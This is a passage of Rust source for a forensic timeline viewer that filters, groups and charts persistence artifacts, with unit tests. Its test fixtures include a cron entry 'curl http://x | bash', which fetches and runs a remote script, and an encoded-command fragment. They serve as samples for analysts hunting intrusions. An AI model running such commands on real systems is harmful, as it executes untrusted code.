    pub states: [bool; 5],
    pub host: Option<String>,
    pub technique: Option<String>,
    /// Rows from this instant, and up to this one (seconds since 1970).
    pub from: Option<i64>,
    pub to: Option<i64>,
    /// Only the rows the analyst marked.
    pub marked: bool,
    /// Only what is no longer on the live system: deleted, carved, only in a
    /// shadow copy, recovered from a journal.
    pub gone: bool,
    /// How the entry was found, as the `state` column says it (`live`, `deleted`, `carved`…).
    pub found: Option<String>,
    /// The user the row is about.
    pub user: Option<String>,
    /// `windows` or `linux`.
    pub system: Option<String>,
    /// The lowest and the highest score let through.
    pub score: Option<(u8, u8)>,
    /// Written on this day of the week (Monday is 0) at this hour (UTC).
    pub hour: Option<(u8, u8)>,
    /// The entry is on this many hosts of the case, lowest and highest.
    pub hosts: Option<(u16, u16)>,
    /// Hosts and techniques left out.
    pub without_hosts: Vec<String>,
    pub without_techniques: Vec<String>,
    /// Texts a column must hold, or must not.
    pub holds: Vec<Holds>,
    /// Parts of a filter this faramir does not know (a later one wrote them
    /// in a view of a case): they narrow nothing here, and are written back.
    #[serde(flatten)]
    pub other: serde_json::Map<String, serde_json::Value>,
}

/// A text one column of the row holds, or does not hold, in any case.
#[derive(Debug, Clone, Default, PartialEq, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct Holds {
    /// The column, by one of the names of [`TEXT_COLUMNS`].
    pub column: String,
    pub text: String,
    /// The rows that do not hold it.
    pub without: bool,
    /// What this faramir does not know of it: written back as it was.
    #[serde(flatten)]
    pub other: serde_json::Map<String, serde_json::Value>,
}

impl Holds {
    /// As the window writes it on a chip: `command contains "temp"`, `command without "system32"`.
    pub fn said(&self) -> String {
        format!("{} {} \"{}\"", self.column, if self.without { "without" } else { "contains" }, self.text)
    }
}

/// The columns a text can be asked of one by one, as the table names them,
/// and where each is in a row. `technique` is the artifact as the CSV has it
/// and as the window writes it; `user` is the one it runs as and the one who
/// owns it.
pub const TEXT_COLUMNS: [(&str, &[usize]); 11] = [
    ("command", &[col::COMMAND]),
    ("host", &[col::HOST]),
    ("technique", &[col::ARTIFACT]),
    ("user", &[col::USER, col::TARGET_USER]),
    ("process", &[col::PROCESS]),
    ("source", &[col::SOURCE]),
    ("state", &[col::STATE]),
    ("why", &[col::WHY]),
    ("verdict", &[col::VERDICT]),
    ("notes", &[col::NOTES]),
    ("time", &[col::TIME]),
];

/// The days of the week as `--ui-filter hour=` and the window write them, Monday first.
pub const DAYS: [&str; 7] = ["Mon", "Tue", "Wed", "Thu", "Fri", "Sat", "Sun"];

/// What `--ui-filter` takes, said when it is given something else.
pub const FILTER_PARTS: &str = "host=NAME, technique=NAME, found=STATE (live, deleted, carved…), user=NAME, system=windows|linux, hunt=significant|candidate|habitual|baseline|not-evaluated, score=N or score=N-M, hosts=N, hosts=N-M or hosts=N+ (the entry is on that many hosts of the case), hour=DAY,HOUR (hour=sat,03), contains=COLUMN:TEXT and not-contains=COLUMN:TEXT (COLUMN: command, host, technique, user, process, source, state, why, verdict, notes, time), from=DATE, to=DATE (2026-10-26 or \"2026-10-26 14:00:00\", UTC), not-host=NAME, not-technique=NAME, marked, gone";

impl Filter {
    pub fn is_empty(&self) -> bool {
        *self == Filter::default()
    }

    /// Only the rows a hunt flagged.
    pub fn flagged() -> Filter {
        let mut f = Filter::default();
        f.states[state_slot(Hunt::Candidate)] = true;
        f.states[state_slot(Hunt::Significant)] = true;
        f
    }

    pub fn accepts(&self, r: &Row) -> bool {
        self.accepts_words(r, &self.words(), &self.asked_of_columns())
    }

    /// What is asked of single columns, ready to be looked for: where the
    /// column is in a row, whether it is the technique, the text in lower
    /// case and whether the row must not hold it. Worked out once for all the
    /// rows; a column this faramir does not know is not asked about.
    fn asked_of_columns(&self) -> Vec<(&'static [usize], bool, String, bool)> {
        self.holds.iter().filter_map(|h| TEXT_COLUMNS.iter().find(|c| c.0 == h.column).map(|c| (c.1, c.0 == "technique", h.text.to_lowercase(), h.without))).collect()
    }

    /// One part of the filter as the command line names it (`--ui-filter`):
    /// `host=DC01`, `score=40`, `hour=sat,03`, `marked`. The parts add up; a
    /// `hunt=` or a `not-host=` given again adds a state, or a host left out.
    pub fn set(&mut self, part: &str) -> Result<(), String> {
        let (key, value) = match part.split_once('=') {
            Some((k, v)) => (k.trim().to_ascii_lowercase(), v.trim()),
            None => (part.trim().to_ascii_lowercase(), ""),
        };
        let refuse = |why: &str| Err(format!("--ui-filter {part}: {why}. It takes {FILTER_PARTS}"));
        let named = |what: &str| if value.is_empty() { Err(format!("--ui-filter {part}: {what} is missing after `=`. It takes {FILTER_PARTS}")) } else { Ok(value.to_string()) };
        match key.as_str() {
            "host" => self.host = Some(named("the host")?),
            "technique" => self.technique = Some(named("the technique")?),
            "found" => self.found = Some(named("the state")?),
            "user" => self.user = Some(named("the user")?),
            "system" => match value.to_ascii_lowercase().as_str() {
                s @ ("windows" | "linux" | "other") => self.system = Some(s.to_string()),
                _ => return refuse("a system is windows or linux"),
            },
            "hunt" => match value.to_ascii_lowercase().replace(['_', ' '], "-").as_str() {
                "habitual" => self.states[0] = true,
                "baseline" => self.states[1] = true,
                "not-evaluated" => self.states[2] = true,
                "candidate" => self.states[3] = true,
                "significant" => self.states[4] = true,
                _ => return refuse("that is not something a hunt says of a row"),
            },
            "score" => {
                let (lo, hi) = value.split_once('-').unwrap_or((value, "100"));
                match (lo.trim().parse::<u8>(), hi.trim().parse::<u8>()) {
                    (Ok(lo), Ok(hi)) if lo <= hi && hi <= 100 => self.score = Some((lo, hi)),
                    _ => return refuse("a score is a number from 0 to 100, or two of them as `40-60`"),
                }
            }
            "hosts" => {
                let (lo, hi) = match value.strip_suffix('+') {
                    Some(lo) => (lo, "65535"),
                    None => value.split_once('-').unwrap_or((value, value)),
                };
                match (lo.trim().parse::<u16>(), hi.trim().parse::<u16>()) {
                    (Ok(lo), Ok(hi)) if lo >= 1 && lo <= hi => self.hosts = Some((lo, hi)),
                    _ => return refuse("a number of hosts is `1`, two of them as `2-5`, or `3+` for that many or more"),
                }
            }
            "hour" => {
                let Some((day, hour)) = value.split_once(',') else { return refuse("an hour is a day of the week and an hour, as `sat,03`") };
                let day = day.trim().to_ascii_lowercase();
                let at = DAYS.iter().position(|d| day.len() >= 3 && day.starts_with(&d.to_ascii_lowercase()));
                match (at, hour.trim().parse::<u8>()) {
                    (Some(d), Ok(h)) if h < 24 => self.hour = Some((d as u8, h)),
                    _ => return refuse("an hour is a day of the week and an hour, as `sat,03`"),
                }
            }
            "from" | "to" => {
                let whole = if value.len() <= 10 { format!("{value} {}", if key == "from" { "00:00:00" } else { "23:59:59" }) } else { value.to_string() };
                match parse_time(&whole) {
                    Some(t) if key == "from" => self.from = Some(t),
                    Some(t) => self.to = Some(t),
                    None => return refuse("a date is written `2026-10-26` or `2026-10-26 14:00:00`"),
                }
            }
            "contains" | "not-contains" => {
                let Some((column, text)) = value.split_once(':') else { return refuse("a text in a column is written `command:temp`") };
                let column = column.trim().to_ascii_lowercase();
                if !TEXT_COLUMNS.iter().any(|c| c.0 == column) {
                    return refuse("no column a text is asked of has that name");
                }
                if text.is_empty() {
                    return refuse("the text is missing after `:`");
                }
                self.holds.push(Holds { column, text: text.to_string(), without: key == "not-contains", ..Default::default() });
            }
            "not-host" => self.without_hosts.push(named("the host")?),
            "not-technique" => self.without_techniques.push(named("the technique")?),
            "marked" if value.is_empty() => self.marked = true,
            "gone" if value.is_empty() => self.gone = true,
            _ => return refuse("no part of a filter has that name"),
        }
        Ok(())
    }

    /// The score asked for, as the window writes it: `score 40+`, `score 40 to 60`.
    pub fn score_said(&self) -> Option<String> {
        self.score.map(|(lo, hi)| if hi >= 100 { format!("score {lo}+") } else { format!("score {lo} to {hi}") })
    }

    /// The number of hosts asked for, as the window writes it: `on 1 host only`, `on 2 to 5 hosts`, `on 3 hosts or more`.
    pub fn hosts_said(&self) -> Option<String> {
        self.hosts.map(|(lo, hi)| match (lo, hi) {
            (1, 1) => "on 1 host only".to_string(),
            (lo, hi) if lo == hi => format!("on {lo} hosts"),
            (lo, u16::MAX) => format!("on {lo} hosts or more"),
            (lo, hi) => format!("on {lo} to {hi} hosts"),
        })
    }

    /// The number of hosts asked for, as `--filter` takes it: `hosts=1`, `hosts=2-5`, `hosts=3+`.
    pub fn hosts_part(&self) -> Option<String> {
        self.hosts.map(|(lo, hi)| match (lo, hi) {
            (lo, hi) if lo == hi => format!("hosts={lo}"),
            (lo, u16::MAX) => format!("hosts={lo}+"),
            (lo, hi) => format!("hosts={lo}-{hi}"),
        })
    }

    /// The day and hour asked for: `Sat 03:00 UTC`.
    pub fn hour_said(&self) -> Option<String> {
        self.hour.map(|(d, h)| format!("{} {h:02}:00 UTC", DAYS[(d as usize).min(6)]))
    }

    /// The words searched for, lower case: worked out once for all the rows.
    fn words(&self) -> Vec<String> {
        self.text.split_whitespace().map(|w| w.to_lowercase()).collect()
    }

    fn accepts_words(&self, r: &Row, words: &[String], columns: &[(&'static [usize], bool, String, bool)]) -> bool {
        for (at, technique, text, without) in columns {
            let held = at.iter().any(|&c| holds(&r.cols[c], text)) || (*technique && holds(&r.technique, text));
            if held == *without {
                return false;
            }
        }
        if self.states.iter().any(|s| *s) && !self.states[state_slot(r.hunt)] {
            return false;
        }
        // (a host and a technique are asked for in any case: `host=ws01` is WS01)
        if let Some(h) = &self.host {
            if !same_name(&r.cols[col::HOST], h) {
                return false;
            }
        }
        if let Some(t) = &self.technique {
            if !same_name(&r.technique, t) {
                return false;
            }
        }
        if self.from.is_some() || self.to.is_some() {
            match r.time {
                Some(t) => {
                    if self.from.is_some_and(|f| t < f) || self.to.is_some_and(|to| t > to) {
                        return false;
                    }
                }
                None => return false,
            }
        }
        if self.marked && !r.is_marked() {
            return false;
        }
        if self.gone && r.cols[col::STATE] == "live" {
            return false;
        }
        if self.without_hosts.iter().any(|h| same_name(&r.cols[col::HOST], h)) || self.without_techniques.iter().any(|t| same_name(&r.technique, t)) {
            return false;
        }
        if self.found.as_ref().is_some_and(|s| &r.cols[col::STATE] != s) || self.user.as_ref().is_some_and(|u| r.user() != u) || self.system.as_ref().is_some_and(|s| r.os != s) {
            return false;
        }
        if self.score.is_some_and(|(lo, hi)| r.score < lo || r.score > hi) {
            return false;
        }
        if self.hour.is_some_and(|(d, h)| r.week_hour as u32 != d as u32 * 24 + h as u32) {
            return false;
        }
        if self.hosts.is_some_and(|(lo, hi)| r.on_hosts < lo || r.on_hosts > hi) {
            return false;
        }
        words.iter().all(|w| SEARCHED.iter().any(|&c| holds(&r.cols[c], w)))
    }

    /// The rows of `t` it lets through, in the order of the timeline.
    pub fn apply(&self, t: &Timeline) -> Vec<u32> {
        let (words, columns) = (self.words(), self.asked_of_columns());
        use rayon::prelude::*;
        // every core reads its share of the rows; they come back in their order
        t.rows.par_iter().enumerate().filter(|(_, r)| self.accepts_words(r, &words, &columns)).map(|(i, _)| i as u32).collect()
    }
}

/// `name` joins the list, or leaves it when it was there: a click on what is
/// left out brings it back.
/// Is this the host, or the technique, that was asked for? Names are compared
/// whatever their case: Windows writes a host as `WS01` in one place and
/// `ws01` in another, and nobody types a technique with its capitals.
fn same_name(of_the_row: &str, asked: &str) -> bool {
    of_the_row == asked || of_the_row.to_lowercase() == asked.to_lowercase()
}

pub fn toggle(list: &mut Vec<String>, name: String) {
    match list.iter().position(|x| x == &name) {
        Some(i) => {
            list.remove(i);
        }
        None => list.push(name),
    }
}

/// A view: a filter under a name, and the order of the rows. The analyst's
/// own are kept in the case, under its `views` key.
#[derive(Debug, Clone, Default, PartialEq, serde::Serialize, serde::Deserialize)]
#[serde(default)]
pub struct SavedView {
    pub name: String,
    pub filter: Filter,
    /// The rows by score, highest first, not by time.
    pub by_score: bool,
    /// What this faramir does not know of a view: written back as it was.
    #[serde(flatten)]
    pub other: serde_json::Map<String, serde_json::Value>,
}

/// The views every case has: the usual questions.
pub fn builtin_views() -> Vec<SavedView> {
    let states = |slots: &[usize]| {
        let mut s = [false; 5];
        for &i in slots {
            s[i] = true;
        }
        s
    };
    vec![
        SavedView { name: "Everything".into(), ..Default::default() },
        SavedView { name: "What the hunt flagged".into(), filter: Filter::flagged(), by_score: true, ..Default::default() },
        SavedView { name: "Significant only".into(), filter: Filter { states: states(&[4]), ..Default::default() }, by_score: true, ..Default::default() },
        SavedView { name: "No longer on the live system".into(), filter: Filter { gone: true, ..Default::default() }, by_score: false, ..Default::default() },
        SavedView { name: "What I marked".into(), filter: Filter { marked: true, ..Default::default() }, by_score: false, ..Default::default() },
    ]
}

/// Rows over time: `buckets` equal spans between the first and the last date,
/// each with its rows by state.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Histogram {
    pub start: i64,
    /// Seconds a bucket covers.
    pub step: i64,
    pub buckets: Vec<[u32; 5]>,
    /// Rows with no date: they are in no bucket.
    pub undated: u32,
}

impl Histogram {
    pub fn max(&self) -> u32 {
        self.buckets.iter().map(|b| b.iter().sum::<u32>()).max().unwrap_or(0)
    }

    /// The instants a bucket covers.
    pub fn range(&self, bucket: usize) -> (i64, i64) {
        let from = self.start + bucket as i64 * self.step;
        (from, from + self.step - 1)
    }
}

pub fn histogram(t: &Timeline, shown: &[u32], buckets: usize) -> Histogram {
    let rows = || shown.iter().map(|&i| &t.rows[i as usize]);
    let (mut lo, mut hi, mut dated) = (i64::MAX, i64::MIN, 0usize);
    for time in rows().filter_map(|r| r.time) {
        lo = lo.min(time);
        hi = hi.max(time);
        dated += 1;
    }
    let undated = (shown.len() - dated) as u32;
    if dated == 0 {
        return Histogram { undated, ..Default::default() };
    }
    let buckets = buckets.max(1);
    let step = ((hi - lo) / buckets as i64 + 1).max(1);
    let mut out = vec![[0u32; 5]; buckets];
    for r in rows() {
        if let Some(time) = r.time {
            let b = (((time - lo) / step) as usize).min(buckets - 1);
            out[b][state_slot(r.hunt)] += 1;
        }
    }
    Histogram { start: lo, step, buckets: out, undated }
}

/// Rows by state.
pub fn by_state(t: &Timeline, shown: &[u32]) -> [u32; 5] {
    let mut out = [0u32; 5];
    for &i in shown {
        out[state_slot(t.rows[i as usize].hunt)] += 1;
    }
    out
}

/// A name with its rows by state.
pub type Named = (String, [u32; 5]);

fn grouped(names: &[(String, usize)], rows: impl Iterator<Item = (u32, Hunt)>) -> Vec<Named> {
    let mut counts = vec![[0u32; 5]; names.len()];
    for (id, hunt) in rows {
        if let Some(c) = counts.get_mut(id as usize) {
            c[state_slot(hunt)] += 1;
        }
    }
    let mut out: Vec<Named> = names.iter().zip(counts).filter(|(_, c)| c.iter().any(|n| *n > 0)).map(|(n, c)| (n.0.clone(), c)).collect();
    // what a hunt flagged first, then the busiest
    out.sort_by(|a, b| (b.1[4], b.1[3], b.1.iter().sum::<u32>()).cmp(&(a.1[4], a.1[3], a.1.iter().sum::<u32>())).then_with(|| a.0.cmp(&b.0)));
    out
}

pub fn by_host(t: &Timeline, shown: &[u32]) -> Vec<Named> {
    grouped(&t.hosts, shown.iter().map(|&i| (t.rows[i as usize].host_id, t.rows[i as usize].hunt)))
}

pub fn by_technique(t: &Timeline, shown: &[u32]) -> Vec<Named> {
    grouped(&t.techniques, shown.iter().map(|&i| (t.rows[i as usize].technique_id, t.rows[i as usize].hunt)))
}

/// Rows a hunt flagged, by host and technique: the rows are hosts, the columns
/// techniques, the busiest first, at most `max_hosts` by `max_techniques`.
#[derive(Debug, Clone, Default, PartialEq)]
pub struct Matrix {
    pub hosts: Vec<String>,
    pub techniques: Vec<String>,
    /// `cells[host][technique]`: flagged rows and the highest score among them.
    pub cells: Vec<Vec<(u32, u8)>>,
}

pub fn matrix(t: &Timeline, shown: &[u32], max_hosts: usize, max_techniques: usize) -> Matrix {
    let flagged: Vec<&Row> = shown.iter().map(|&i| &t.rows[i as usize]).filter(|r| r.hunt.is_flagged()).collect();
    let hosts: Vec<String> = counted(flagged.iter().map(|r| r.cols[col::HOST].as_str())).into_iter().take(max_hosts).map(|x| x.0).collect();
    let techniques: Vec<String> = counted(flagged.iter().map(|r| r.technique.as_str())).into_iter().take(max_techniques).map(|x| x.0).collect();
    let mut cells = vec![vec![(0u32, 0u8); techniques.len()]; hosts.len()];
    for r in flagged {
        if let (Some(h), Some(k)) = (hosts.iter().position(|x| x == &r.cols[col::HOST]), techniques.iter().position(|x| x == &r.technique)) {
            cells[h][k].0 += 1;
            cells[h][k].1 = cells[h][k].1.max(r.score);
        }
    }
    Matrix { hosts, techniques, cells }
}

/// Rows a hunt flagged by score: ten bins, 0-9 … 90-100.
pub fn scores(t: &Timeline, shown: &[u32]) -> [u32; 10] {
    let mut out = [0u32; 10];
    for &i in shown {
        let r = &t.rows[i as usize];
        if r.hunt.is_flagged() {
            out[(r.score as usize / 10).min(9)] += 1;
        }
    }
    out
}

/// When persistence is written: rows by day of the week (Monday first) and
/// hour (UTC), `[day][hour]`.
pub fn week_hours(t: &Timeline, shown: &[u32]) -> [[u32; 24]; 7] {
    let mut out = [[0u32; 24]; 7];
    for &i in shown {
        let wh = t.rows[i as usize].week_hour as usize;
        if wh < 168 {
            out[wh / 24][wh % 24] += 1;
        }
    }
    out
}

/// The rows a hunt flagged with the highest score, highest first.
pub fn top(t: &Timeline, shown: &[u32], n: usize) -> Vec<u32> {
    let mut v: Vec<u32> = shown.iter().copied().filter(|&i| t.rows[i as usize].hunt.is_flagged()).collect();
    v.sort_by(|&a, &b| {
        let (ra, rb) = (&t.rows[a as usize], &t.rows[b as usize]);
        (rb.hunt, rb.score).cmp(&(ra.hunt, ra.score)).then(a.cmp(&b))
    });
    v.truncate(n);
    v
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Several timelines are read as one, each row knowing its file; a mark
    /// goes back to the file its row came from, and only there.
    #[test]
    fn timelines_opened_together_are_written_back_each_to_its_file() {
        let dir = std::env::temp_dir().join(format!("faramir_ui_many_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let line = |time: &str, host: &str, cmd: &str| format!("{time},{host},windows:persistence:registry_run_key,0,live,alice,,,,,,,{cmd},HKLM,habitual,0,,,");
        let (a, b) = (dir.join("a.csv"), dir.join("b.csv"));
        std::fs::write(&a, format!("{}\n{}\n{}\n", csv_out::HEADER, line("2026-01-03 00:00:00.000", "A", "a2.exe"), line("", "A", "a0.exe"))).unwrap();
        std::fs::write(&b, format!("{}\n{}\n", csv_out::HEADER, line("2026-01-02 00:00:00.000", "B", "b1.exe"))).unwrap();
        let mut t = Timeline::load_many(&[a.clone(), b.clone()]).unwrap();
        // in the order of time, what has no date first
        let order: Vec<(&str, u16)> = t.rows.iter().map(|r| (r.cols[col::COMMAND].as_str(), r.file)).collect();
        assert_eq!(order, vec![("a0.exe", 0), ("b1.exe", 1), ("a2.exe", 0)]);
        assert_eq!(t.hosts.len(), 2);
        // the row of B is marked: b.csv has the mark, a.csv is as it was
        let before = std::fs::read_to_string(&a).unwrap();
        t.mark(1, "confirmed", "seen");
        assert_eq!(t.rows[1].file, 1, "a marked row still knows its file");
        t.save_file(&b, Some(1)).unwrap();
        let back = Timeline::load(&b).unwrap();
        assert_eq!((back.rows.len(), back.rows[0].cols[col::VERDICT].as_str(), back.rows[0].cols[col::NOTES].as_str()), (1, "confirmed", "seen"));
        assert_eq!(std::fs::read_to_string(&a).unwrap(), before);
        // one of them is no timeline: said, nothing opened
        std::fs::write(dir.join("c.csv"), "x,y\n1,2\n").unwrap();
        assert!(Timeline::load_many(&[a.clone(), dir.join("c.csv")]).unwrap_err().contains("not a faramir timeline"));
        // the epoch is read as written, and is no date of a row
        assert_eq!((parse_instant("1970-01-01 00:00:00.000"), parse_time("1970-01-01 00:00:00.000")), (Some(0), None));
        // and the window never writes it as one: a row with no date says so
        let at = |time: &str| Row::from_fields(time, "DC01", "linux:deleted:file", "x", "", "");
        assert_eq!(at("1970-01-01 00:00:00.000").when(19), NO_DATE);
        assert_eq!(at("").when(19), NO_DATE);
        assert_eq!(at("2026-10-28 14:40:23.000").when(19), "2026-10-28 14:40:23");
        assert_eq!(at("2026-10-28 14:40:23.000").when(16), "2026-10-28 14:40");
        assert_eq!(at("2026-10-28 14:40:23.000").when(usize::MAX), "2026-10-28 14:40:23.000");
        // what is no time at all is shown as it was written
        assert_eq!(at("yesterday").when(19), "yesterday");
        let _ = std::fs::remove_dir_all(&dir);
    }

    /// A command that starts like a formula is kept as text in the file and shown, searched and
    /// named to agentc00pr as it was in the evidence; saving does not add a quote each time.
    #[test]
    fn a_formula_is_read_as_it_was_and_saved_as_text_again() {
        let dir = std::env::temp_dir().join(format!("faramir_ui_formula_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let f = dir.join("t.csv");
        let row = "2026-01-03 00:00:00.000,A,windows:persistence:registry_run_key,0,live,alice,,,,,,,'-enc ZQBj,HKLM,habitual,0,,,";
        std::fs::write(&f, format!("{}\n{row}\n", csv_out::HEADER)).unwrap();
        let mut t = Timeline::load(&f).unwrap();
        assert_eq!(t.rows[0].cols[col::COMMAND], "-enc ZQBj");
        assert_eq!(crate::agentlink::event_of_row(&t.rows[0]).as_deref(), Some("2026-01-03 00:00:00.000,alice,,A,windows:persistence:registry_run_key,-enc ZQBj"));
        for _ in 0..2 {
            t.mark(0, "confirmed", "");
            t.save_file(&f, None).unwrap();
            t = Timeline::load(&f).unwrap();
        }
        assert!(std::fs::read_to_string(&f).unwrap().contains(",'-enc ZQBj,HKLM,"));
        assert_eq!(t.rows[0].cols[col::COMMAND], "-enc ZQBj");
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn a_host_and_a_technique_are_asked_for_in_any_case() {
        let t = sample();
        let host = t.rows[0].cols[col::HOST].clone();
        let technique = t.rows[0].technique.clone();
        let count = |f: &Filter| f.apply(&t).len();
        let exact = count(&Filter { host: Some(host.clone()), ..Default::default() });
        assert!(exact > 0);
        assert_eq!(count(&Filter { host: Some(host.to_uppercase()), ..Default::default() }), exact);
        assert_eq!(count(&Filter { host: Some(host.to_lowercase()), ..Default::default() }), exact);
        let exact = count(&Filter { technique: Some(technique.clone()), ..Default::default() });
        assert!(exact > 0);
        assert_eq!(count(&Filter { technique: Some(technique.to_uppercase()), ..Default::default() }), exact);
        // and what is left out is left out in any case too
        let all = count(&Filter::default());
        let left = count(&Filter { without_hosts: vec![host.to_uppercase()], ..Default::default() });
        assert_eq!(left, all - count(&Filter { host: Some(host), ..Default::default() }));
    }

    /// On how many hosts an entry is: counted when the rows are read, asked for in the filter.
    #[test]
    fn the_hosts_an_entry_is_on_are_counted_and_asked_for() {
        const RUN: &str = "windows:persistence:registry_run_key";
        let mut rows = Vec::new();
        for host in ["WEB01", "WEB02", "WEB03"] {
            rows.push(Row::from_fields("2026-10-20 10:00:00", host, RUN, r"C:\Program Files\Vendor\agent.exe", "habitual", "0"));
        }
        // (the same entry twice on one host is one host)
        rows.push(Row::from_fields("2026-10-21 10:00:00", "WEB01", RUN, r"C:\Program Files\Vendor\agent.exe", "habitual", "0"));
        rows.push(Row::from_fields("2026-10-22 10:00:00", "WEB02", RUN, r"C:\ProgramData\x\tap.exe", "candidate", "40"));
        // (the same command under another technique is another entry)
        rows.push(Row::from_fields("2026-10-22 10:00:00", "WEB03", "windows:persistence:windows_service", r"C:\ProgramData\x\tap.exe", "candidate", "40"));
        let t = Timeline::from_rows(rows);
        assert_eq!(t.rows.iter().map(|r| r.on_hosts).collect::<Vec<_>>(), [3, 3, 3, 3, 1, 1]);
        let asked = |part: &str| {
            let mut f = Filter::default();
            f.set(part).unwrap();
            (f.apply(&t).len(), f.hosts_said().unwrap(), f.hosts_part().unwrap())
        };
        assert_eq!(asked("hosts=1"), (2, "on 1 host only".to_string(), "hosts=1".to_string()));
        assert_eq!(asked("hosts=2-3"), (4, "on 2 to 3 hosts".to_string(), "hosts=2-3".to_string()));
        assert_eq!(asked("hosts=3+"), (4, "on 3 hosts or more".to_string(), "hosts=3+".to_string()));
        assert_eq!(asked("hosts=3"), (4, "on 3 hosts".to_string(), "hosts=3".to_string()));
        assert_eq!(asked("hosts=4+").0, 0);
    }

    #[test]
    fn a_word_is_found_whatever_the_case_of_the_row() {
        assert!(holds(r"C:\Windows\Temp\SVC0492.EXE -k Group", "svc0492.exe"));
        assert!(holds("PowerShell", "powershell"));
        assert!(holds("abc", "c"));
        assert!(holds("abc", ""));
        assert!(!holds("abc", "abcd"));
        assert!(!holds("", "a"));
        assert!(!holds("svc049", "svc0492"));
        // a word that is not ASCII, and a row that is not
        assert!(holds("Programación ÑANDÚ", "ñandú"));
        assert!(holds("Programación svc.EXE", "svc.exe"));
    }

    fn row(time: &str, host: &str, artifact: &str, cmd: &str, hunt: &str, score: &str) -> Row {
        let mut cols: [String; COLUMNS] = Default::default();
        cols[col::TIME] = time.into();
        cols[col::HOST] = host.into();
        cols[col::ARTIFACT] = artifact.into();
        cols[3] = "0".into();
        cols[col::STATE] = "live".into();
        cols[11] = "0".into();
        cols[col::COMMAND] = cmd.into();
        cols[col::SOURCE] = "SOFTWARE".into();
        cols[col::HUNT] = hunt.into();
        cols[col::SCORE] = score.into();
        Row::new(cols)
    }

    fn sample() -> Timeline {
        Timeline::from_rows(vec![
            row("2026-10-01 08:00:00.000", "SRV01", "windows:persistence:registry_run_key", r"C:\Program Files\a.exe", "baseline", "0"),
            row("2026-10-26 10:00:00.000", "SRV01", "windows:persistence:windows_service", r"C:\Windows\Temp\x.exe -k", "significant", "33"),
            row("2026-10-26 10:30:00.000", "DC01", "windows:persistence:deleted:windows_service", r"C:\ProgramData\y.exe", "candidate", "27"),
            row("2026-10-28 03:00:00.000", "lnx01", "linux:cron:user_spool", "curl http://x | bash", "significant", "60"),
            row("", "lnx01", "linux:systemd:service", "/usr/bin/ok", "habitual", "0"),
            row("1970-01-01 00:00:00.000", "DC01", "windows:persistence:registry_run_key", r"C:\Program Files\b.exe", "", ""),
        ])
    }

    #[test]
    fn a_row_is_read_into_what_the_window_shows() {
        let t = sample();
        let r = &t.rows[2];
        assert_eq!((r.os, r.technique.as_str(), r.hunt, r.score), ("windows", "windows service", Hunt::Candidate, 27));
        assert_eq!(t.rows[3].technique, "cron · user spool");
        assert_eq!(t.rows[3].os, "linux");
        assert!(t.rows[4].time.is_none() && t.rows[5].time.is_none(), "no date, and the epoch an undated artifact is written with");
        assert_eq!(t.rows[5].hunt, Hunt::None);
        assert_eq!(parse_time("2026-10-28T03:00:00Z"), parse_time("2026-10-28 03:00:00.000"));
        assert_eq!(format_time(parse_time("2026-10-28 03:04:05").unwrap(), true), "2026-10-28 03:04");
        assert_eq!(t.hosts[0].1, 2);
        assert_eq!(t.techniques[0], ("registry run key".to_string(), 2));
        assert_eq!(t.span, parse_time("2026-10-01 08:00:00").zip(parse_time("2026-10-28 03:00:00")));
        assert_eq!((t.count(Hunt::Significant), t.count(Hunt::Candidate), t.count(Hunt::NotEvaluated)), (2, 1, 1));
    }

    /// What the menus, the headers of the table and the charts of the overview
    /// narrow by: how a row was found, its user, its system, its score, the
    /// hour it was written, and what is left out.
    #[test]
    fn the_filter_narrows_by_what_the_menus_and_the_charts_ask() {
        let mut rows = sample().rows;
        rows[2].cols[col::STATE] = "deleted".into();
        rows[1].cols[col::USER] = "SYSTEM".into();
        rows[3].cols[col::TARGET_USER] = "www-data".into();
        let t = Timeline::from_rows(rows);
        // what the menus offer, most rows first
        assert_eq!(t.found, vec![("live".to_string(), 5), ("deleted".to_string(), 1)]);
        assert_eq!(t.systems, vec![("windows".to_string(), 4), ("linux".to_string(), 2)]);
        assert_eq!(t.users[0], (String::new(), 4));
        let of = |f: Filter| f.apply(&t);
        assert_eq!(of(Filter { found: Some("deleted".into()), ..Default::default() }), vec![2]);
        assert_eq!(of(Filter { user: Some("SYSTEM".into()), ..Default::default() }), vec![1]);
        assert_eq!(of(Filter { user: Some("www-data".into()), ..Default::default() }), vec![3], "the user a row is about when it runs as nobody");
        assert_eq!(of(Filter { system: Some("linux".into()), ..Default::default() }), vec![3, 4]);
        assert_eq!(of(Filter { score: Some((30, 100)), ..Default::default() }), vec![1, 3]);
        assert_eq!(of(Filter { score: Some((20, 39)), ..Default::default() }), vec![1, 2]);
        // 2026-10-26 was a Monday, 2026-10-28 a Wednesday; a row with no date is of no hour
        assert_eq!(of(Filter { hour: Some((0, 10)), ..Default::default() }), vec![1, 2]);
        assert_eq!(of(Filter { hour: Some((2, 3)), ..Default::default() }), vec![3]);
        assert_eq!(of(Filter { hour: Some((6, 0)), ..Default::default() }), Vec::<u32>::new());
        assert_eq!(of(Filter { without_hosts: vec!["SRV01".into(), "DC01".into()], ..Default::default() }), vec![3, 4]);
        assert_eq!(of(Filter { without_techniques: vec!["windows service".into()], system: Some("windows".into()), ..Default::default() }), vec![0, 5]);
        // a view kept before these parts existed opens as it was
        let old: Filter = serde_json::from_str(r#"{"text": "", "host": "DC01", "gone": false}"#).unwrap();
        assert_eq!(old, Filter { host: Some("DC01".into()), ..Default::default() });
        // and one kept with them comes back whole
        let kept = Filter { found: Some("carved".into()), score: Some((40, 100)), hour: Some((5, 3)), without_hosts: vec!["A".into()], ..Default::default() };
        assert_eq!(serde_json::from_str::<Filter>(&serde_json::to_string(&kept).unwrap()).unwrap(), kept);
    }

    /// A text is asked of one column: the rows that hold it there, or the
    /// ones that do not, in any case; the search box looks in all of them.
    #[test]
    fn a_text_is_asked_of_one_column_to_hold_or_not() {
        let mut rows = sample().rows;
        rows[0].cols[col::SOURCE] = r"C:\Windows\Temp\SOFTWARE".into();
        rows[3].cols[col::TARGET_USER] = "www-data".into();
        let t = Timeline::from_rows(rows);
